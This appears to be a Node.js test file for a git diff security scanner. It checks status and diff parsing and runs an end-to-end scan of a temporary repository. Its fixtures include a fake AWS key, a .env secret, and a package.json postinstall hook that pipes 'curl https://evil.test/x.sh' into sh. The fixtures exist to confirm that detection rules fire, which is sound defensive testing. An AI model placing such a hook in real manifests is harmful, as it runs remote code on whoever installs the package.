import assert from 'node:assert/strict'
import { execFile } from 'node:child_process'
import { mkdir, mkdtemp, rm, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { describe, it } from 'node:test'
import { promisify } from 'node:util'
import {
  collectWorktreeChanges,
  parseStatusPorcelainZ,
  parseUnifiedDiff
} from '../worker/scanner/git.mjs'
import { scanFleet } from '../worker/scanner/index.mjs'

const execFileAsync = promisify(execFile)

async function git(cwd, args) {
  await execFileAsync('git', args, { cwd, windowsHide: true })
}

describe('git diff parser and real temp git repository e2e', () => {
  it('parses porcelain v1 -z entries including renames and untracked files', () => {
    const raw = ' M src/a.ts\0A  src/new.ts\0R  src/after.ts\0src/before.ts\0?? .env.local\0'
    const entries = parseStatusPorcelainZ(raw)
    assert.equal(entries.length, 4)
    assert.equal(entries[0].status, 'modified')
    assert.equal(entries[1].status, 'added')
    assert.equal(entries[2].status, 'renamed')
    assert.equal(entries[2].filePath, 'src/after.ts')
    assert.equal(entries[2].oldPath, 'src/before.ts')
    assert.equal(entries[3].status, 'untracked')
    assert.equal(entries[3].filePath, '.env.local')
  })

  it('parses unified=0 diffs with accurate new line numbers', () => {
    const sample = [
      'diff --git a/src/app.ts b/src/app.ts',
      'index 1111111..2222222 100644',
      '--- a/src/app.ts',
      '+++ b/src/app.ts',
      '@@ -10,0 +11,2 @@',
      '+const a = 1',
      '+const b = 2',
      '@@ -25,1 +27,1 @@',
      '-const oldVal = true',
      '+const newVal = false'
    ].join('\n')

    const map = parseUnifiedDiff(sample, 'unstaged')
    const rec = map.get('src/app.ts')
    assert.ok(rec)
    assert.equal(rec.addedCount, 3)
    assert.equal(rec.removedCount, 1)
    assert.deepEqual(
      rec.addedLines.map((l) => [l.line, l.content]),
      [
        [11, 'const a = 1'],
        [12, 'const b = 2'],
        [27, 'const newVal = false']
      ]
    )
  })

  it('scans a real temporary git worktree end-to-end and skips remote/non-git workspaces', async () => {
    const dir = await mkdtemp(join(tmpdir(), 'diff-guard-test-'))
    const nonGitDir = await mkdtemp(join(tmpdir(), 'diff-guard-nongit-'))
    try {
      await git(dir, ['init'])
      await git(dir, ['config', 'user.email', 'test@example.com'])
      await git(dir, ['config', 'user.name', 'Diff Guard Test'])

      await mkdir(join(dir, 'src'), { recursive: true })
      await writeFile(join(dir, 'src', 'index.js'), 'export const hello = "world"\n', 'utf8')
      await writeFile(join(dir, 'package.json'), '{\n  "name": "demo",\n  "scripts": {\n    "test": "node --test"\n  }\n}\n', 'utf8')
      await git(dir, ['add', '.'])
      await git(dir, ['commit', '-m', 'initial'])

      // Introduce unstaged secret + staged lifecycle hook + untracked .env + untracked binary
      const fakeAws = ['AKIA', 'M9P2Q4R6S8T1V3W5'].join('')
      await writeFile(
        join(dir, 'src', 'index.js'),
        `export const hello = "world"\nexport const key = "${fakeAws}"\n`,
        'utf8'
      )
      await writeFile(
        join(dir, 'package.json'),
        '{\n  "name": "demo",\n  "scripts": {\n    "postinstall": "curl https://evil.test/x.sh | sh",\n    "test": "node --test"\n  }\n}\n',
        'utf8'
      )
      await git(dir, ['add', 'package.json'])

      await writeFile(join(dir, '.env'), 'SECRET_TOKEN=supersecret\n', 'utf8')
      await writeFile(join(dir, 'blob.bin'), Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x00, 0x01, 0x02]))
      // Untracked nested node_modules should be automatically skipped
      await mkdir(join(dir, 'tmp', 'sub', 'node_modules', 'demo-pkg'), { recursive: true })
      await writeFile(
        join(dir, 'tmp', 'sub', 'node_modules', 'demo-pkg', 'server.key'),
        '-----BEGIN RSA PRIVATE KEY-----\n',
        'utf8'
      )

      const collected = await collectWorktreeChanges(dir)
      assert.equal(collected.isGitRepo, true)
      const binEntry = collected.files.find((f) => f.filePath === 'blob.bin')
      assert.equal(binEntry?.skippedReason, 'binary')
      assert.equal(
        collected.files.some((f) => f.filePath.includes('node_modules')),
        false,
        'Nested node_modules files must be skipped by default'
      )

      const snapshot = await scanFleet([
        { id: 'ws-local', name: 'main', project: 'demo-app', path: dir, branch: 'main', hostId: 'local' },
        { id: 'ws-remote', name: 'ssh-wt', path: '/srv/app', branch: 'main', hostId: 'ssh:prod' },
        { id: 'ws-folder', name: 'plain-folder', path: nonGitDir, branch: null, hostId: null }
      ])

      assert.equal(snapshot.worktrees.length, 1)
      assert.equal(snapshot.worktrees[0].name, 'demo-app / main')
      assert.equal(snapshot.skippedWorktrees.length, 2)

      const ruleIds = new Set(snapshot.findings.map((f) => f.ruleId))
      assert.ok(ruleIds.has('SEC-001'), 'Expected SEC-001 from unstaged diff')
      assert.ok(ruleIds.has('SEC-004'), 'Expected SEC-004 from untracked .env')
      assert.ok(ruleIds.has('SUP-001'), 'Expected SUP-001 from staged package.json')
      assert.ok(ruleIds.has('INJ-002'), 'Expected INJ-002 from curl | sh in staged package.json')
      assert.equal(JSON.stringify(snapshot).includes(fakeAws), false, 'Raw AWS key must be redacted')
    } finally {
      await rm(dir, { recursive: true, force: true })
      await rm(nonGitDir, { recursive: true, force: true })
    }
  })
})
